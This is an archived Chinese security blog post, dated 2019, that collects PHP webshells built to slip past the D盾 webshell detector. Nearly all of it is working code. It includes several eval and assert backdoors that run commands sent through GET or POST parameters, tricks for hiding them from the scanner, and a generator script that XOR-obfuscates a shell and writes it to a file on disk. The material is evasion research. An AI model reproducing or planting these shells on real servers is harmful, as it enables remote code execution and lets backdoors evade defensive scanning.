---
title: PHP Webshell Bypass | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/webshell-bypass
published_at: '2019-08-12'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- bypass
summary: 可以发现的规律是当已经定义的变量和循环的变量名一致时，D盾就不是那么敏感了。
license: 版权归原作者所有
content_hash: sha256:195c2d8dfcfd7c7318fe3ac7aa0396610ac4e2ac057dc42d244ba19b7f223259
---

> **原文标题**：PHP Webshell Bypass | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/webshell-bypass>
> **发布日期**：2019-08-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[bypass](/categories/bypass/)

# PHP Webshell Bypass

可以发现的规律是当已经定义的变量和循环的变量名一致时，D盾就不是那么敏感了。

Y4er2019年8月12日2 分钟阅读

[#bypass](/tags/bypass/)

准备写一个长期更新的免杀webshell总结

2019-10-12

一个符号bypass

<https://forum.90sec.com/t/topic/513/1>

```php
<?php
function test($name){#
    eval($name);
}

test($_GET['code']);
?>
```

2019-08-15

<https://evi1.cn/post/bypass-shell/>

```php
<?php
$a = $_POST['cmd'];
$var = "phpnb {${eval($a)}}";
```

2019-08-12

![20190812215816](./images/01.webp)

2019-08-09

疯狂免杀

![20190809144327](./images/02.webp)

2019-08-07

```php
<?php
function a()
{
    return '' + @$_POST['a'];
}

eval(a());
```

再来一个三元表达式的

![20190807111622](./images/03.webp)

2019-08-06

常量过D盾

<https://secquan.org/Notes/1069997>

```php
<?php
sprintf("123");
sprintf("123");
sprintf("123");
$a=$_GET['a'];
define("Test", "$a",true);
assert(TesT);
?>
```

另一种思路反序列化过D盾，代码自己写

再一种思路 创建对象重复定义变量成员过D盾

2019-05-30

ASCII码显示不出来的字符做变量过D盾

<https://github.com/th1k404/unishell>

<http://ascii.911cha.com/>

```php
<?php
if($_GET['␄']){
    $␄=$_GET['␄'];
    @preg_replace("/abcde/e",$␄, "abcdefg");
}
?>
```

可以自己修改

2019-05-21

<https://github.com/yzddmr6/webshell-venom>

利用随机异或无限免杀d盾

蚁剑插件版请移步:

<https://github.com/yzddmr6/as_webshell_venom>

```php
<?php
//code by Mr6
error_reporting(0);
	function randomkeys($length)
{
   $pattern = '`~-=!@#$%^&*_/+?<>{}|:[]abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ';
    for($i=0;$i<$length;$i++)
    {
        $key[$i]= $pattern{mt_rand(0,strlen($pattern)-1)};    //生成php随机数
    }
    return $key;
}
	function randname($length)
{
   $pattern = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ';
    for($i=0;$i<$length;$i++)
    {
        @$key.= $pattern{mt_rand(0,strlen($pattern)-1)};    //生成php随机数
    }
    return $key;
}
	$str=randomkeys(6);
	$bname=randname(4);
	$lname=strrev(strtolower($bname));
	$str2="assert";
			echo "<?php \n";
			echo "header('HTTP/1.1 404');\n";
			echo "class  ".$bname."{ public \$c='';\nfunction __destruct(){\n";
	for ($i=0;$i<6;$i++)
	{
		$name="_".$i;
		$str3[$i]=bin2hex($str[$i] ^$str2[$i]);
		echo "$"."$name=";
	echo "'".$str[$i]."'"."^"."\"\\x".$str3[$i]."\";\n";
	}
	$aa='$db=$_0.$_1.$_2.$_3.$_4.$_5;';
	echo $aa;
	echo "\n";
	echo '@$db ("$this->c");}}';
	echo "\n";
	echo "\${$lname}=new {$bname}();\n";
	echo "@\${$lname}->c=\$_POST['Mr6'];\n";
	echo "?>\n";
	@$file=$_GET['file'];
	$html = ob_get_contents();
	if (isset($file)){
	if(file_put_contents($file,$html))
	echo "\n\n\n".$file."   save success!";}
	else {echo "Please input the file name like '?file=xxx.txt'";}
	?>
```

2019-05-11

```php
<?php
function a(){
	return $a=$_POST['1'];
}
@assert(a());
?>
```

![image.jpg](./images/04.webp)

```php
<?php
$value=$key = "a";
foreach($_POST as $key=>$value){
	assert($value);
}
```

![image.jpg](./images/05.webp)

**可以发现的规律是当已经定义的变量和循环的变量名一致时，D盾就不是那么敏感了**

[← 上一篇**PHP反序列化学习**](/posts/unserialize/)

[下一篇 →**使用powershell导出剪切板图片**](/posts/dump-clipboard-image/)

Continue reading

## 相关文章

[bypass](/categories/bypass/)2019年1月25日1 分钟阅读

## [PHP利用Apache、Nginx的特性实现免杀Webshell](/posts/apache-nginx-webshell/)

getdefinedvars()、getallheaders()是两个特性函数，我们可以通过这两个函数来构造我们的webshell。

[#apache](/tags/apache/)[#nginx](/tags/nginx/)[#shell](/tags/shell/)[#bypass](/tags/bypass/)

[→](/posts/apache-nginx-webshell/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年5月26日2 分钟阅读

## [Moxa MXsecurity 硬编码认证绕过/SSH伪shell命令注入](/posts/mxsecurity-command-injection-and-hardcoded-credential/)

登录ssh 用admin用户登录只有一个cli程序，不是bash，需要挂载vmdk修改/etc/shadow文件，改掉user1用户的密码。

[#bypass](/tags/bypass/)[#python](/tags/python/)[#jwt](/tags/jwt/)[#RCE](/tags/RCE/)

[→](/posts/mxsecurity-command-injection-and-hardcoded-credential/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年5月16日6 分钟阅读

## [Trend Micro Mobile Security 认证绕过/文件上传/文件包含 RCE](/posts/trend-micro-mobile-security-rce/)

WFUser权限绕过+setcertificatesconfig文件上传+getWidgetPoolManager文件包含，很明显的组合拳。

[#CVE](/tags/CVE/)[#PHP](/tags/PHP/)[#getshell](/tags/getshell/)[#bypass](/tags/bypass/)[#upload](/tags/upload/)

[→](/posts/trend-micro-mobile-security-rce/)
